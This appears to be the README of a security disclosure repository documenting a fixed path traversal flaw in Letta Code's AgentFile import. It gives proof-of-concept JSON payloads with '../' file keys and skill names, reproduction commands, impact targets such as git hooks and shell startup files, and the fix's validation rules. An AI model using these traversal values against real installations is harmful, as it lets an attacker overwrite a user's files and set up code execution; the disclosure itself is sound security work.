# Letta Code AgentFile Path Traversal PoC

This repository contains harmless proof-of-concept AgentFiles for a Letta Code `--import` path traversal issue in local skill extraction.

The issue was fixed in Letta Code PR:

- https://github.com/letta-ai/letta-code/pull/2777

## Summary

When Letta Code imports an AgentFile (`.af`), it also extracts any embedded skills from the file and writes them into the imported agent's skills directory.

Before the fix, the importer trusted two attacker-controlled values from the `.af` file:

1. `skills[].name`
2. keys inside `skills[].files`

Those values were passed into `path.resolve()` and then written to disk without checking that the resolved path stayed inside the intended skill directory.

This allowed a malicious `.af` file to write files outside the imported skill directory as the local user running `letta --import`.

## Affected code path

The vulnerable flow was in `src/agent/import.ts`:

```ts
extractSkillsFromAf()
  -> skill.name used to build skillDir
  -> skills[].files keys used as file paths
  -> resolve(...)
  -> writeFile(...)
```

Conceptually, the unsafe operations were:

```ts
const skillDir = resolve(destDir, skill.name);
```

and:

```ts
const fullPath = resolve(skillDir, filePath);
await writeFile(fullPath, content, "utf-8");
```

`resolve()` normalizes `../` segments, but it does not enforce that the final path remains inside the intended destination directory.

## PoC files

This repository includes two PoCs.

### 1. `poc-write-file-outside.af`

This uses a normal-looking skill name, but escapes through an embedded file path:

```json
{
  "name": "safe-skill",
  "files": {
    "SKILL.md": "...",
    "../../../../../../OH_MY_FILE.md": "..."
  }
}
```

`SKILL.md` is included because a valid Letta skill directory is expected to contain a `SKILL.md` file. The traversal does not depend on `SKILL.md` itself; it comes from the additional embedded file key. That extra key can be any attacker-chosen relative path, such as:

```text
../../../../../../OH_MY_FILE.md
```

On a typical Linux install, importing this file can write:

```text
~/OH_MY_FILE.md
```

instead of writing only under the imported agent's skill directory.

### 2. `poc-skill-name-traversal.af`

This escapes through the skill name itself:

```json
{
  "name": "../../../../../LETTA_AF_IMPORT_SKILL_NAME_ESCAPE",
  "files": {
    "SKILL.md": "..."
  }
}
```

On a typical Linux install, importing this file can create:

```text
~/LETTA_AF_IMPORT_SKILL_NAME_ESCAPE/SKILL.md
```

## Impact

A malicious AgentFile can write or overwrite files that are writable by the local user running Letta Code.

Potential impact includes writing to:

- project files
- local configuration files
- git hooks
- shell startup files
- agent memory files
- scripts or files that may later be executed by the user or by tooling

These PoCs are intentionally non-destructive and only write marker files/directories.

## Reproduction

> Only run this in a test environment you control.

Clone this repository:

```bash
git clone https://github.com/KY64/letta-af-path-traversal-poc.git
cd letta-af-path-traversal-poc
```

Remove old markers if present:

```bash
rm -f ~/OH_MY_FILE.md
rm -rf ~/LETTA_AF_IMPORT_SKILL_NAME_ESCAPE
```

### Reproduce embedded file path traversal

Run:

```bash
letta --import ./poc-write-file-outside.af -p "Say ok" --output-format text || true
```

Check for the marker:

```bash
test -f ~/OH_MY_FILE.md \
  && echo "VULNERABLE: ~/OH_MY_FILE.md was created" \
  || echo "Not reproduced / fixed"
```

Expected result on vulnerable versions:

```text
VULNERABLE: ~/OH_MY_FILE.md was created
```

### Reproduce skill name traversal

Run:

```bash
letta --import ./poc-skill-name-traversal.af -p "Say ok" --output-format text || true
```

Check for the marker directory/file:

```bash
test -f ~/LETTA_AF_IMPORT_SKILL_NAME_ESCAPE/SKILL.md \
  && echo "VULNERABLE: skill directory escaped to ~/LETTA_AF_IMPORT_SKILL_NAME_ESCAPE" \
  || echo "Not reproduced / fixed"
```

Expected result on vulnerable versions:

```text
VULNERABLE: skill directory escaped to ~/LETTA_AF_IMPORT_SKILL_NAME_ESCAPE
```

## Cleanup

```bash
rm -f ~/OH_MY_FILE.md
rm -rf ~/LETTA_AF_IMPORT_SKILL_NAME_ESCAPE
```

You may also delete any throwaway imported agents created during testing.

## Fix

The issue was fixed in:

- https://github.com/letta-ai/letta-code/pull/2777

The fix adds validation and path confinement during AgentFile skill extraction.

### Skill name validation

Imported skill names are validated before being used as path segments.

The fixed importer rejects skill names containing traversal or path separators, including values like:

```text
../outside
nested/skill
nested\skill
.
..
```

The import-side maximum skill name length is aligned with the existing Letta skill creator validator limit.

### Embedded file path validation

Embedded `skills[].files` paths are validated before writing.

The fixed importer rejects paths such as:

```text
../../outside.txt
nested/../outside.txt
/absolute/path
C:\temp\outside.txt
nested\outside.txt
```

Writes are routed through a safe resolver that verifies the final resolved path remains inside the intended skill directory before `writeFile()` is called.

## Expected behavior after the fix

On a fixed Letta Code version, importing these PoC files should fail during skill extraction or skip the unsafe write. The marker files should not be created:

```bash
test ! -f ~/OH_MY_FILE.md && echo "file path traversal blocked"
test ! -f ~/LETTA_AF_IMPORT_SKILL_NAME_ESCAPE/SKILL.md && echo "skill name traversal blocked"
```

## Safety note

This repository is for authorized security testing and maintainer verification only.

The payloads are intentionally harmless. Do not replace them with destructive writes or run modified payloads on systems you do not own or do not have permission to test.
